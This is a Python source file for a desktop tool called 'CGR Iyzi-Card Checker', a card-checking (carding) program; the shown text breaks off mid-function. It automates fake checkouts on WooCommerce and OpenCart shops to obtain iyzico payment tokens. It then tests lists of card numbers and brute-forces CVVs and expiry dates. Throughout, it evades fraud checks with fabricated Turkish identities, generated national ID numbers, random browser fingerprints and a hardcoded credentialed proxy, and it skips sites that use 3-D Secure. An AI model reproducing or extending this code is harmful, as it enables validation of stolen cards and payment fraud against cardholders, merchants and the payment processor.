"""Tool 3: CGR Iyzi-Card Checker — check cards against stored APIs with token pooling.

CVV/MMYY uses platform-aware token generation (WOO Blocks/traditional, OpenCart AJAX)
and fraud-safe payment requests (fingerprint + real name + proper headers).
"""
import os, sys, random, threading, time, hashlib, string, re
from concurrent.futures import ThreadPoolExecutor, as_completed
import customtkinter as ctk
import requests
import urllib3
urllib3.disable_warnings()

_BASE = os.path.dirname(os.path.dirname(os.path.dirname(os.path.abspath(__file__))))
if _BASE not in sys.path: sys.path.insert(0, _BASE)

from app.utils import (RED, RED_HOVER, BG_DARK, BG_CARD, BORDER, FG_WHITE, FG_DIM, FG_GREEN, FG_RED,
                        FONT, FONT_SMALL, FONT_MONO, FONT_TITLE,
                        make_red_button, make_button, make_entry, make_label, make_card, make_results_box,
                        ThreadedTask, ThrottledWriter, format_card, ProxyToggle, load_file_dialog)
from app.database import get_apis, delete_api

_BLOCKED_PLATFORMS = {'shopify', 'wix', 'ideasoft', 'ticimax', 'tsoft'}
_3DS_PROXY = "http://f348de2fb10dea66f7e5:0e792d40c2be734a@gw.dataimpulse.com:823"
_PX = {"http": _3DS_PROXY, "https": _3DS_PROXY}

_FIRST_NAMES = ['Ahmet','Burak','Can','Enes','Murat','Ali','Emre','Baris','Omer','Hakan',
                'Mehmet','Mustafa','Kemal','Eren','Faruk','Serkan','Deniz','Cem','Tolga','Onur']
_LAST_NAMES = ['Yilmaz','Kaya','Demir','Ozturk','Celik','Sahin','Acar','Eren','Korkmaz','Arslan',
               'Dogan','Koc','Kurt','Aydin','Polat','Ozer','Keskin','Aksoy','Erdogan','Yildiz']

_FRAUD_KW = ['ödeme güvenlik denetimini geçemedi', 'odeme guvenlik denetimini gecemedi']
_LIVE_KW = ['ödeme bilgisi güvenlik denetimini', 'odeme bilgisi guvenlik denetimini',
            'geçersiz işlem', 'gecersiz islem',
            'internet alışverişine kapalı', 'internet alisverisine kapali',
            'kart sahibi banka', 'kartınız internet', '3d secure',
            'internetten alışverişe kapalı']


def _gen_name():
    return f"{random.choice(_FIRST_NAMES)} {random.choice(_LAST_NAMES)}"


def _gen_fingerprint():
    s = ''.join(random.choices(string.ascii_letters + string.digits, k=32))
    return {'language': 'tr', 'timezone': -180, 'hasSessionStorage': True, 'hasLocalStorage': True,
            'hasIndexedDb': True, 'hasOpenDb': True, 'platform': 'false', 'hasLiedLanguage': False,
            'hasLiedResolution': False, 'hasLiedOS': False, 'hasLiedBrowser': False,
            'maxTouchPoints': 0, 'touchEventSuccess': False, 'hasTouchStart': False,
            'fingerprintHash': hashlib.md5(s.encode()).hexdigest()}


def _gen_email():
    f = random.choice(_FIRST_NAMES).lower()
    l = random.choice(_LAST_NAMES).lower()
    return f'{f}.{l}{random.randint(1,999)}@gmail.com'


def _gen_phone():
    return f'+9053{random.randint(1,9)}{random.randint(1000000,9999999)}'


def _gen_tc():
    d = [random.randint(1, 9)] + [random.randint(0, 9) for _ in range(8)]
    s_odd = sum(d[i] for i in range(0, 9, 2))
    s_even = sum(d[i] for i in range(1, 8, 2))
    d10 = (s_odd * 7 - s_even) % 10
    d11 = (sum(d) + d10) % 10
    return ''.join(map(str, d)) + str(d10) + str(d11)


def _pay_with_fingerprint(token, price, card, mm, yy, cvv):
    """Fraud-safe payment request with fingerprint, real name, proper headers."""
    payload = {
        'price': str(price), 'paidPrice': str(price),
        'paymentChannel': 'WEB',
        'paymentCard': {
            'cardNumber': card, 'cardHolderName': _gen_name(),
            'expireYear': '20' + yy if len(yy) == 2 else yy,
            'expireMonth': mm, 'cvc': cvv,
            'registerConsumerCard': False, 'registerCard': 0,
        },
        'browserFingerprint': _gen_fingerprint()
    }
    headers = {
        'Accept': 'application/json', 'Accept-Language': 'tr-TR,tr;q=0.9',
        'Content-Type': 'application/json',
        'Origin': 'https://cpp.iyzipay.com', 'Referer': 'https://cpp.iyzipay.com/',
        'User-Agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 Chrome/143.0.0.0 Safari/537.36',
        'X-IYZI-TOKEN': token
    }
    try:
        r = requests.post('https://api.iyzipay.com/payment/iyzipos/checkoutform/auth/ecom',
                          headers=headers, json=payload, proxies=_PX, timeout=45, verify=False)
        j = r.json()
        return j.get('status', '?'), j.get('errorCode', ''), j.get('errorMessage', '')
    except Exception as e:
        return 'error', '', str(e)[:50]


def _get_cpp_price(token):
    try:
        r = requests.get(f'https://cpp.iyzipay.com/?token={token}&lang=tr',
                         proxies=_PX, timeout=12, verify=False,
                         headers={'User-Agent': 'Mozilla/5.0 Chrome/143.0.0.0'})
        if r.status_code != 200: return None
        for pat in [r'price\s*:\s*(\d+(?:\.\d+)?)', r'"paidPrice"\s*:\s*"?(\d+(?:[.,]\d+)?)"?',
                    r'paidPrice\s*[:=]\s*"?(\d+(?:[.,]\d+)?)"?']:
            m = re.search(pat, r.text)
            if m:
                val = float(m.group(1).replace(',', '.'))
                if 0.5 < val < 200000: return val
    except Exception: pass
    return None


def _extract_token_from_html(html, url=''):
    for pat in [r'cpp\.iyzipay\.com\?token=([a-f0-9\-]+)',
                r'"token"\s*:\s*"([a-f0-9\-]+)"',
                r"token\s*:\s*'([a-f0-9\-]+)'",
                r'token\s*:\s*"([a-f0-9\-]+)"',
                r'([a-f0-9]{8}-[a-f0-9]{4}-[a-f0-9]{4}-[a-f0-9]{4}-[a-f0-9]{12})']:
        m = re.search(pat, html, re.I)
        if m:
            t = m.group(1)
            if len(t) >= 30 and '-' in t and len(t) <= 50:
                return t
    return None


def _extract_price_from_html(html):
    for pat in [r'price\s*:\s*(\d+(?:\.\d+)?)', r'pwiPrice\s*:\s*(\d+(?:\.\d+)?)',
                r'"paidPrice"\s*:\s*"?(\d+(?:[.,]\d+)?)"?']:
        m = re.search(pat, html)
        if m:
            try:
                p = float(m.group(1).replace(',', '.'))
                if 0.5 < p < 200000: return p
            except: pass
    return None


def _gen_token_woo(site):
    """WooCommerce token generation. Proven flow: products -> cart -> checkout -> order-pay -> token."""
    base = f'https://{site}' if not site.startswith('http') else site
    s = requests.Session()
    s.headers['User-Agent'] = 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) Chrome/143.0.0.0 Safari/537.36'
    s.verify = False

    # 1) Find products
    pids = []
    for page in [base, f'{base}/shop/', f'{base}/magaza/', f'{base}/urunler/', f'{base}/tr/shop/']:
        try:
            r = s.get(page, timeout=15)
            pids = re.findall(r'data-product_id="(\d+)"', r.text)
            if not pids: pids = re.findall(r'add-to-cart=(\d+)', r.text)
            if not pids: pids = re.findall(r'"product_id"\s*:\s*(\d+)', r.text)
            if not pids: pids = re.findall(r'post-(\d+).*?product', r.text)
            if pids: break
        except: continue
    if not pids:
        try:
            r = s.get(f'{base}/wp-json/wc/store/v1/products?per_page=5', timeout=10)
            if r.status_code == 200:
                for p in r.json():
                    pids.append(str(p['id']))
        except: pass
    if not pids: return None, None

    random.shuffle(pids)

    # 2) Add to cart (try multiple products in case of out-of-stock)
    added = False
    for pid in pids[:8]:
        try:
            ar = s.post(f'{base}/?wc-ajax=add_to_cart',
                       data={'product_id': pid, 'quantity': '1'},
                       headers={'X-Requested-With': 'XMLHttpRequest'}, timeout=10)
            if ar.status_code == 200 and 'error' not in ar.text.lower():
                added = True; break
        except: pass
        try:
            ar2 = s.get(f'{base}/?add-to-cart={pid}', timeout=10, allow_redirects=True)
            if ar2.status_code in (200, 302):
                added = True; break
        except: pass
    if not added: return None, None

    # 3) Get checkout page
    co_html = ''
    for path in ['/checkout/', '/odeme/', '/siparis/', '/odeme-ve-teslimat/', '/alisveris/']:
        try:
            r = s.get(f'{base}{path}', timeout=15)
            if r.status_code == 200 and len(r.text) > 3000:
                co_html = r.text; break
        except: continue
    if not co_html: return None, None

    # 4) Find nonces (Blocks API + traditional)
    blocks_nonce = None
    for pat in [r'storeApiNonce["\']?\s*[:=]\s*["\']([^"\']+)',
                r'x-wc-store-api-nonce["\']?\s*[:=]\s*["\']([^"\']+)',
                r'wpApiSettings[^}]*nonce["\']?\s*:\s*["\']([^"\']+)']:
        m = re.search(pat, co_html, re.I)
        if m:
            blocks_nonce = m.group(1); break
    if not blocks_nonce:
        try:
            api_r = s.get(f'{base}/wp-json/wc/store/v1/checkout',
                         headers={'accept': 'application/json'}, timeout=10)
            blocks_nonce = api_r.headers.get('x-wc-store-api-nonce') or api_r.headers.get('Nonce')
        except: pass

    trad_nonce = None
    for pat in [r'woocommerce-process-checkout-nonce[^>]*value="([^"]+)"',
                r'name=["\']woocommerce-process-checkout-nonce["\'][^>]*value=["\']([^"\']+)']:
        m = re.search(pat, co_html, re.I)
        if m: trad_nonce = m.group(1); break

    if not blocks_nonce and not trad_nonce: return None, None

    first = random.choice(_FIRST_NAMES)
    last = random.choice(_LAST_NAMES)
    email = _gen_email()
    phone = _gen_phone()
    addr = f'Ataturk Cad No {random.randint(1, 100)}'
    redirect_url = None

    # 5a) Blocks API checkout
    if blocks_nonce:
        data = {
            'billing_address': {'first_name': first, 'last_name': last,
                'address_1': addr, 'address_2': '', 'city': 'Istanbul', 'state': 'TR34',
                'postcode': '34000', 'country': 'TR', 'email': email, 'phone': phone},
            'shipping_address': {'first_name': first, 'last_name': last,
                'address_1': addr, 'address_2': '', 'city': 'Istanbul', 'state': 'TR34',
                'postcode': '34000', 'country': 'TR'},
            'payment_method': 'iyzico',
            'payment_data': [{'key': 'wc-iyzico-new-payment-method', 'value': False}],
            'customer_note': '', 'create_account': False, 'extensions': {}
        }
        try:
            r2 = s.post(f'{base}/wp-json/wc/store/v1/checkout', json=data,
                       headers={'Content-Type': 'application/json',
                                'Nonce': blocks_nonce,
                                'x-wc-store-api-nonce': blocks_nonce,
                                'x-wp-nonce': blocks_nonce},
                       timeout=30)
            if r2.status_code == 200:
                j = r2.json()
                pr = j.get('payment_result', {})
                redirect_url = pr.get('redirect_url') or j.get('redirect')
                if not redirect_url and j.get('order_id'):
                    redirect_url = f"{base}/checkout/order-pay/{j['order_id']}/?key={j.get('order_key','')}"
        except: pass

    # 5b) Traditional checkout fallback
    if not redirect_url and trad_nonce:
        pay_method = 'iyzico'
        for m in re.findall(r'value="([^"]*iyz[^"]*)"', co_html, re.I):
            pay_method = m; break
        form = {
            'billing_first_name': first, 'billing_last_name': last,
            'billing_address_1': addr, 'billing_address_2': '', 'billing_city': 'Istanbul',
            'billing_state': 'TR34', 'billing_postcode': '34000', 'billing_country': 'TR',
            'billing_phone': phone, 'billing_email': email,
            'shipping_first_name': first, 'shipping_last_name': last,
            'shipping_address_1': addr, 'shipping_address_2': '', 'shipping_city': 'Istanbul',
            'shipping_state': 'TR34', 'shipping_postcode': '34000', 'shipping_country': 'TR',
            'payment_method': pay_method, 'terms': 'on', 'terms-field': '1',
            'woocommerce-process-checkout-nonce': trad_nonce,
            '_wp_http_referer': '/checkout/'
        }
        try:
            r3 = s.post(f'{base}/?wc-ajax=checkout', data=form,
                       headers={'Content-Type': 'application/x-www-form-urlencoded; charset=UTF-8',
                                'X-Requested-With': 'XMLHttpRequest'},
                       timeout=30, allow_redirects=False)
            try:
                j3 = r3.json()
                if j3.get('result') == 'success':
                    redirect_url = j3.get('redirect', '')
            except: pass
        except: pass

    if not redirect_url:
        return None, None
    # Turkish WooCommerce uses siparis-ode instead of order-pay
    pay_markers = ['order-pay', 'siparis-ode', 'key=wc_order']
    if not any(m in redirect_url.lower() for m in pay_markers):
        return None, None

    # 6) Follow redirect -> extract token
    try:
        r4 = s.get(redirect_url, timeout=15)
        token = _extract_token_from_html(r4.text, r4.url)
        price = _extract_price_from_html(r4.text)
        return token, price
    except:
        return None, None


def _gen_token_oc(site):
    """OpenCart token generation: cart/add -> guest checkout -> iyzico token endpoint."""
    base = f'https://{site}' if not site.startswith('http') else site
    s = requests.Session()
    s.headers['User-Agent'] = 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) Chrome/143.0.0.0 Safari/537.36'
    h = {'X-Requested-With': 'XMLHttpRequest'}

    # Find products
    pids = []
    for page in [base, f'{base}/index.php?route=common/home']:
        try:
            r = s.get(page, timeout=10, verify=False)
            pids = list(set(re.findall(r'data-product[_-]id="(\d+)"', r.text) +
                            re.findall(r'product_id=(\d+)', r.text)))
            if pids: break
        except: continue
    if not pids: return None, None

    # Add to cart
    added = False
    for pid in pids[:5]:
        try:
            ar = s.post(f'{base}/index.php?route=checkout/cart/add',
                        data={'product_id': pid, 'quantity': 1}, headers=h, timeout=10, verify=False)
            txt = ar.text.lower()
            if 'success' in txt or 'başar' in txt:
                added = True; break
        except: continue
    if not added: return None, None

    # Visit checkout to init session
    try: s.get(f'{base}/index.php?route=checkout/checkout', timeout=10, verify=False)
    except: pass

    first, last = random.choice(_FIRST_NAMES), random.choice(_LAST_NAMES)
    email = _gen_email()
    phone = _gen_phone()
    tc = _gen_tc()

    # Guest save
    guest_data = {'firstname': first, 'lastname': last, 'email': email, 'telephone': phone,
                  'customer_group_id': '1', 'agree': '1', 'tc_id': tc, 'tckn': tc, 'fax': ''}
    for ep in ['checkout/guest/save', 'checkout/register/save', 'checkout/login/save']:
        try:
            s.post(f'{base}/index.php?route={ep}', data=guest_data, headers=h, timeout=8, verify=False)
        except: pass

    # Address save
    addr_data = {'firstname': first, 'lastname': last, 'company': '', 'company_id': tc,
                 'tax_id': tc, 'address_1': f'Ataturk Cad No {random.randint(1, 100)}',
                 'address_2': '', 'city': 'Istanbul', 'postcode': '34000', 'country_id': '223',
                 'zone_id': '3549'}
    for ep in ['checkout/payment_address/save', 'checkout/guest/save',
               'checkout/shipping_address/save', 'checkout/guest_shipping/save']:
        try:
            s.post(f'{base}/index.php?route={ep}', data=addr_data, headers=h, timeout=8, verify=False)
        except: pass

    # Shipping method
    for ship in ['flat_rate.flat_rate', 'free.free', 'flat.flat', 'weight.weight_1']:
        try:
            s.post(f'{base}/index.php?route=checkout/shipping_method/save',
                   data={'shipping_method': ship, 'comment': ''}, headers=h, timeout=8, verify=False)
            break
        except: pass

    # Payment method (iyzico)
    try:
        r_pm = s.get(f'{base}/index.php?route=checkout/checkout', headers=h, timeout=8, verify=False)
        iyz_method = 'iyzico'
        for m in re.findall(r'value="([^"]*(?:iyzico|iyzipay|pwi)[^"]*)"', r_pm.text, re.I):
            iyz_method = m; break
        s.post(f'{base}/index.php?route=checkout/payment_method/save',
               data={'payment_method': iyz_method, 'agree': '1', 'comment': ''},
               headers=h, timeout=8, verify=False)
    except: pass

    # Get iyzico token from various endpoints
    token_eps = [
        '/index.php?route=extension/payment/iyzico/getcheckoutformtoken',
        '/index.php?route=extension/payment/iyzico_checkout_form/gettoken',
        '/index.php?route=extension/iyzico/payment/iyzico/getcheckoutformtoken',
        '/index.php?route=payment/iyzico/getcheckoutformtoken',
        '/index.php?route=extension/payment/iyzico/getToken',
        '/index.php?route=extension/payment/iyzico/getcallback',
        '/index.php?route=extension/payment/iyzico/confirm',
        '/index.php?route=checkout/confirm',
    ]
    token = None
    for ep in token_eps:
        try:
            r = s.post(f'{base}{ep}', headers=h, timeout=8, verify=False)
            if r.status_code != 200 or len(r.text) < 10: continue
            token = _extract_token_from_html(r.text)
            if token: break
            try:
                j = r.json()
                t = j.get('token') or j.get('checkoutFormToken') or ''
                if t and len(t) > 15: token = t; break
            except: pass
        except: continue

    if not token:
        try:
            r = s.get(f'{base}/index.php?route=checkout/checkout', timeout=8, verify=False)
            token = _extract_token_from_html(r.text)
        except: pass

    if not token: return None, None

    price = _get_cpp_price(token)
    return token, price


class TokenPool:
    def __init__(self, max_uses=5):
        self._tokens = []
        self._lock = threading.Lock()
        self._idx = 0
        self._max_uses = max_uses

    def add(self, token, price):
        self._tokens.append({'token': token, 'price': price, 'uses': 0})

    def size(self):
        return len(self._tokens)

    def available(self):
        return sum(1 for t in self._tokens if t['uses'] < self._max_uses)

    def get_next(self):
        with self._lock:
            if not self._tokens: return None
            for _ in range(len(self._tokens)):
                t = self._tokens[self._idx]
                self._idx = (self._idx + 1) % len(self._tokens)
                if t['uses'] < self._max_uses:
                    t['uses'] += 1
                    return t['token'], t['price']
            return None


class CardTool(ctk.CTkFrame, ThrottledWriter):
    def __init__(self, master, log_panel):
        super().__init__(master, fg_color='#0d0d0d')
        self.log = log_panel
        self._task = None
        self._session_cache = {}

        make_label(self, text="CGR Iyzi-Card Checker", font=FONT_TITLE).pack(anchor='w', pady=(0, 8))

        api_row = ctk.CTkFrame(self, fg_color='transparent')
        api_row.pack(fill='x', pady=(0, 6))
        make_label(api_row, text="API:").pack(side='left', padx=(0, 5))
        self._apis = get_apis()
        api_names = [self._fmt_api(a) for a in self._apis] if self._apis else ["No APIs"]
        self.api_combo = ctk.CTkComboBox(api_row, values=api_names, font=FONT, width=450,
                                          fg_color='#1a1a1a', border_color='#333',
                                          dropdown_fg_color='#1a1a1a')
        self.api_combo.pack(side='left', padx=(0, 8))
        ctk.CTkButton(api_row, text="Refresh", font=FONT_SMALL, fg_color='#333',
                       hover_color='#444', width=70, command=self._refresh_apis).pack(side='left')

        cards_frame = ctk.CTkFrame(self, fg_color='transparent')
        cards_frame.pack(fill='both', expand=True, pady=(0, 4))
        left = ctk.CTkFrame(cards_frame, fg_color='transparent')
        left.pack(side='left', fill='both', expand=True, padx=(0, 6))
        make_label(left, text="Cards (cc|mm|yy|cvv):", font=FONT_SMALL).pack(anchor='w')
        self.card_text = ctk.CTkTextbox(left, font=FONT_MONO, fg_color='#0e0e0e', height=100)
        self.card_text.pack(fill='both', expand=True)

        right_panel = ctk.CTkFrame(cards_frame, fg_color='transparent', width=240)
        right_panel.pack(side='right', fill='y')
        right_panel.pack_propagate(False)
        ctk.CTkButton(right_panel, text="Load .txt", font=FONT_SMALL, fg_color='#333',
                       hover_color='#444', command=self._load_cards).pack(fill='x', pady=(8, 6))
        make_label(right_panel, text="Single (cc|mm|yy|cvv):", font=FONT_SMALL).pack(anchor='w', pady=(4, 2))
        self.single_entry = make_entry(right_panel, placeholder="cc|mm|yy|cvv", width=220)
        self.single_entry.pack(fill='x')
        make_label(right_panel, text="CVV val (cc|mm|yy):", font=FONT_SMALL).pack(anchor='w', pady=(4, 2))
        self.cvv_card_entry = make_entry(right_panel, placeholder="cc|mm|yy", width=220)
        self.cvv_card_entry.pack(fill='x')
        make_label(right_panel, text="MM/YY val (cc only):", font=FONT_SMALL).pack(anchor='w', pady=(4, 2))
        self.mmyy_card_entry = make_entry(right_panel, placeholder="4489003805543994", width=220)
        self.mmyy_card_entry.pack(fill='x')

        settings = ctk.CTkFrame(self, fg_color='transparent')
        settings.pack(fill='x', pady=(4, 4))
        make_label(settings, text="Threads:").pack(side='left', padx=(0, 5))
        self.thread_slider = ctk.CTkSlider(settings, from_=1, to=100, number_of_steps=99, width=110)
        self.thread_slider.set(30)
        self.thread_slider.pack(side='left', padx=(0, 3))
        self.thread_lbl = ctk.CTkLabel(settings, text="30", font=FONT_SMALL, text_color=FG_DIM, width=30)
        self.thread_lbl.pack(side='left', padx=(0, 8))
        self.thread_slider.configure(command=lambda v: self.thread_lbl.configure(text=str(int(v))))
        make_label(settings, text="Tokens:").pack(side='left', padx=(0, 3))
        self.token_count_entry = make_entry(settings, placeholder="10", width=50)
        self.token_count_entry.insert(0, "10")
        self.token_count_entry.pack(side='left', padx=(0, 8))
        make_label(settings, text="Uses/Tok:").pack(side='left', padx=(0, 3))
        self.max_uses_entry = make_entry(settings, placeholder="5", width=40)
        self.max_uses_entry.insert(0, "5")
        self.max_uses_entry.pack(side='left', padx=(0, 8))
        self.proxy_toggle = ProxyToggle(settings)
        self.proxy_toggle.pack(side='left', padx=(6, 0))

        btn_row = ctk.CTkFrame(self, fg_color='transparent')
        btn_row.pack(fill='x', pady=(4, 4))
        self.bulk_btn = make_red_button(btn_row, "Bulk Check", command=lambda: self._start('bulk'))
        self.bulk_btn.pack(side='left', padx=(0, 6))
        self.single_btn = make_red_button(btn_row, "Single Check", command=lambda: self._start('single'))
        self.single_btn.pack(side='left', padx=(0, 6))
        self.cvv_btn = make_red_button(btn_row, "Validate CVV", command=lambda: self._start('cvv'))
        self.cvv_btn.pack(side='left', padx=(0, 6))
        self.mmyy_btn = make_red_button(btn_row, "Validate MM/YY", command=lambda: self._start('mmyy'))
        self.mmyy_btn.pack(side='left', padx=(0, 6))
        self.stop_btn = ctk.CTkButton(btn_row, text="Stop", font=FONT, fg_color='#333',
                                       hover_color='#444', command=self._stop, state='disabled')
        self.stop_btn.pack(side='left')

        self.progress = ctk.CTkProgressBar(self, progress_color=RED, fg_color='#222')
        self.progress.set(0)
        self.progress.pack(fill='x', pady=(2, 2))
        self.counter_lbl = make_label(self, text="Ready", font=FONT_SMALL)
        self.counter_lbl.pack(anchor='w')
        self.results = ctk.CTkTextbox(self, font=FONT_MONO, fg_color='#0e0e0e', text_color=FG_WHITE,
                                       state='disabled', height=100)
        self.results.pack(fill='both', expand=True, pady=(4, 0))
        self._tw_init(self.results, self.counter_lbl, self.progress)

    def _write(self, text): self._tw_write(text)
    def _update_counter(self, text): self._tw_set_counter(text)
    def _update_progress(self, val): self._tw_set_progress(val)

    def _done(self):
        try:
            self.after(0, lambda: self._set_buttons(True))
            self.after(0, lambda: self.stop_btn.configure(state='disabled'))
        except: pass

    def _set_buttons(self, enabled):
        st = 'normal' if enabled else 'disabled'
        for b in [self.bulk_btn, self.single_btn, self.cvv_btn, self.mmyy_btn]:
            b.configure(state=st)

    @staticmethod
    def _fmt_api(a):
        ds = a.get('three_ds', '')
        tag = 'NON-3DS' if 'CLOSED' in ds or 'NON' in ds else '3DS'
        price = a.get('price', '')
        p_str = f" {price}TL" if price else ""
        plat = (a.get('platform') or 'unknown').upper()
        if plat == 'WOOCOMMERCE': plat = 'WOO'
        elif plat == 'OPENCART': plat = 'OC'
        return f"#{a['id']} {a['site']} ({tag}){p_str} [{plat}]"

    def _refresh_apis(self):
        self._apis = get_apis()
        names = [self._fmt_api(a) for a in self._apis] if self._apis else ["No APIs"]
        self.api_combo.configure(values=names)
        if names: self.api_combo.set(names[0])
        self.log.log(f"Refreshed. {len(self._apis)} APIs.")

    def _get_api(self):
        if not self._apis: return None
        sel = self.api_combo.get()
        try:
            aid = int(sel.split('#')[1].split(' ')[0])
            for a in self._apis:
                if a['id'] == aid: return a
        except: pass
        return self._apis[0] if self._apis else None

    def _load_cards(self):
        lines = load_file_dialog("Select cards .txt")
        if lines:
            self.card_text.delete('1.0', 'end')
            self.card_text.insert('1.0', '\n'.join(lines))
            self.log.log(f"Loaded {len(lines)} cards")

    def _start(self, mode):
        if self._task and self._task.running: return
        api = self._get_api()
        if not api:
            self.log.log("No API selected. Create APIs first.")
            return
        self.log.clear()
        threads = int(self.thread_slider.get())
        use_proxy = self.proxy_toggle.is_on()
        token_count = int(self.token_count_entry.get() or '10')
        max_uses = int(self.max_uses_entry.get() or '5')
        single_raw = self.single_entry.get().strip()
        cvv_raw = self.cvv_card_entry.get().strip()
        mmyy_raw = self.mmyy_card_entry.get().strip()
        bulk_raw = self.card_text.get('1.0', 'end').strip()
        self.progress.set(0)
        self._set_buttons(False)
        self.stop_btn.configure(state='normal')
        self._task = ThreadedTask(self._run, on_done=self._done,
                                  mode=mode, api=api, threads=threads,
                                  use_proxy=use_proxy, token_count=token_count,
                                  max_uses=max_uses, single_raw=single_raw,
                                  cvv_raw=cvv_raw, mmyy_raw=mmyy_raw,
                                  bulk_raw=bulk_raw)
        self._task.start()

    def _stop(self):
        if self._task: self._task.stop()
        self._done()
        self._update_counter("Stopped")

    def _run(self, mode, api, threads, use_proxy, token_count, max_uses,
             single_raw, cvv_raw, mmyy_raw, bulk_raw, stop_flag=None):
        from app.settings import get_proxy_formatted, get_proxy_dict
        try:
            from iyzico import get_token, check_card, _iyzico_req, check_3ds
        except ImportError:
            from cgrautoiyzi.iyzico import get_token, check_card, _iyzico_req, check_3ds

            try:
                import iyzico as _im
                if use_proxy:
                    _im.proxy = get_proxy_formatted()
                    _im.proxies = get_proxy_dict()
                else:
                    _im.proxy = None
                    _im.proxies = {}
            except: pass

        site = api['site']
        api_id = api['id']
        stored_token = api['token']
        price = api.get('price') or None
        platform = (api.get('platform') or 'unknown').lower()

        # --- single check ---
        if mode == 'single':
            try:
                from iyzico import setup_checkout_session, resubmit_token, _get_cpp_price as iyz_cpp
            except ImportError:
                from cgrautoiyzi.iyzico import setup_checkout_session, resubmit_token, _get_cpp_price as iyz_cpp

            cache = self._session_cache.get(site)
            if cache and cache['state']:
                self._write(f"Resubmitting checkout for {site}...")
                tok, cache['state'] = resubmit_token(cache['state'])
                if tok:
                    fresh_token = tok
                    tok_price = cache['price']
                    self._write(f"  Token ready (session reused)")
                else:
                    self._write(f"  Resubmit failed, rebuilding session...")
                    del self._session_cache[site]
                    cache = None
            if not cache or not cache.get('state'):
                self._write(f"Setting up checkout session for {site}...")
                state = setup_checkout_session(f'https://{site}')
                if state:
                    tok, state = resubmit_token(state)
                    if tok:
                        fresh_token = tok
                        tok_price = iyz_cpp(tok) or price
                        self._session_cache[site] = {'state': state, 'price': tok_price}
                        self._write(f"  Session cached, price={tok_price} TL")
                    else:
                        fresh_token, fr = get_token(f'https://{site}')
                        if not fresh_token: fresh_token = stored_token
                        tok_price = iyz_cpp(fresh_token) or price
                else:
                    fresh_token, fr = get_token(f'https://{site}')
                    if not fresh_token: fresh_token = stored_token
                    tok_price = iyz_cpp(fresh_token) or price

            _orig_check = check_card
            def _safe_check(token, cc, mm, yy, cvv, p=None):
                res = _orig_check(token, cc, mm, yy, cvv, p)
                if isinstance(res, str) and '3d secure' in res.lower():
                    delete_api(api_id)
                    self._write(f"\n  !! 3DS DETECTED - API #{api_id} ({site}) auto-deleted.")
                    self.log.log(f"3DS detected on #{api_id} {site} - API removed.")
                return res
            self._single_check(_safe_check, fresh_token, tok_price, single_raw)
            return

        # --- CVV/MMYY: platform restriction ---
        if mode in ('cvv', 'mmyy') and platform in _BLOCKED_PLATFORMS:
            self._write(f"CVV/MMYY sadece WooCommerce ve OpenCart API'lerde calisiyor.")
            self._write(f"Bu API: [{platform.upper()}] - desteklenmiyor.")
            self.log.log(f"Platform [{platform}] CVV/MMYY icin uygun degil.")
            return

        # --- bulk/cvv/mmyy: 3DS check first ---
        self._write(f"Checking 3DS status for #{api_id} {site}...")
        try:
            fresh_token, _ = get_token(f'https://{site}')
            if not fresh_token: fresh_token = stored_token
            ds, _inst_price = check_3ds(fresh_token)
            is_3ds = 'CLOSED ALL' not in ds and 'NON' not in ds
        except Exception:
            is_3ds = False
            ds = "CHECK FAILED"

        if is_3ds:
            delete_api(api_id)
            self._write(f"  3DS DETECTED: {ds} - API #{api_id} ({site}) auto-deleted. Aborting.")
            self.log.log(f"3DS ON for #{api_id} {site} - removed.")
            return

        self._write(f"  3DS OK: {ds}\n")
        if _inst_price: price = _inst_price

        if mode == 'bulk':
            try:
                from iyzico import setup_checkout_session, resubmit_token, _get_cpp_price as iyz_cpp
            except ImportError:
                from cgrautoiyzi.iyzico import setup_checkout_session, resubmit_token, _get_cpp_price as iyz_cpp
            cache = self._session_cache.get(site)
            state = cache['state'] if cache and cache.get('state') else None
            if not state:
                state = setup_checkout_session(f'https://{site}')
            self._bulk_check(check_card, setup_checkout_session, resubmit_token,
                             iyz_cpp, site, price, bulk_raw, stop_flag, state)
        elif mode in ('cvv', 'mmyy'):
            pool = self._build_token_pool(site, platform, token_count, max_uses, threads, stop_flag)
            if not pool or pool.size() == 0:
                self._write("Failed to build token pool.")
                return
            if mode == 'cvv':
                self._validate_cvv(pool, cvv_raw, threads, stop_flag)
            else:
                self._validate_mmyy(pool, mmyy_raw, threads, stop_flag)

    # --- TOKEN POOL (platform-aware, no resubmit) ---
    def _build_token_pool(self, site, platform, target, max_uses, threads, stop_flag):
        """Build token pool using full checkout sessions per token (WOO or OC)."""
        pool = TokenPool(max_uses=max_uses)
        lock = threading.Lock()

        gen_fn = _gen_token_oc if platform == 'opencart' else _gen_token_woo
        plat_label = 'OC' if platform == 'opencart' else 'WOO'
        self._write(f"Building token pool [{plat_label}]: {target} tokens, {threads} threads, {max_uses} uses/tok")

        def _worker():
            fails = 0
            max_fails = 10
            while True:
                with lock:
                    if pool.size() >= target: return
                if stop_flag and stop_flag.is_set(): return
                tok, tok_price = gen_fn(site)
                if not tok:
                    fails += 1
                    if fails >= max_fails:
                        self._write(f"  Token gen failed {fails}x, giving up")
                        return
                    continue
                if not tok_price:
                    tok_price = _get_cpp_price(tok)
                with lock:
                    if pool.size() >= target: return
                    pool.add(tok, tok_price)
                    sz = pool.size()
                self._write(f"  [{sz}/{target}] token ready ({tok_price} TL)")
                self._update_counter(f"Pool: {sz}/{target}")
                self._update_progress(sz / target)

        with ThreadPoolExecutor(max_workers=min(threads, 10)) as ex:
            futs = [ex.submit(_worker) for _ in range(min(threads, 10))]
            for f in futs: f.result()

        cap = pool.size() * max_uses
        self._write(f"\nToken pool ready: {pool.size()} tokens x {max_uses} uses = ~{cap} requests")
        self.log.log(f"Token pool: {pool.size()} tokens ready")
        return pool

    def _parse_cards(self, raw):
        lines = [l.strip() for l in raw.split('\n') if l.strip()]
        return [format_card(l) for l in lines if format_card(l)]

    # --- BULK CHECK (1 token per card, session reuse) ---
    def _bulk_check(self, check_card, setup_checkout_session, resubmit_token,
                    _get_cpp_price, site, price, bulk_raw, stop_flag, state=None):
        cards = self._parse_cards(bulk_raw)
        if not cards:
            self.log.log("No valid cards.")
            return
        total = len(cards)
        self.log.log(f"Bulk checking {total} cards (1 token each)...")
        outpath = os.path.join(_BASE, 'cgrresults.txt')
        results = []
        pay_price = self._session_cache.get(site, {}).get('price') or None

        if not state:
            self._write(f"Setting up checkout session for {site}...")
            state = setup_checkout_session(f'https://{site}')
            if not state:
                self._write("  Session setup failed.")
                return

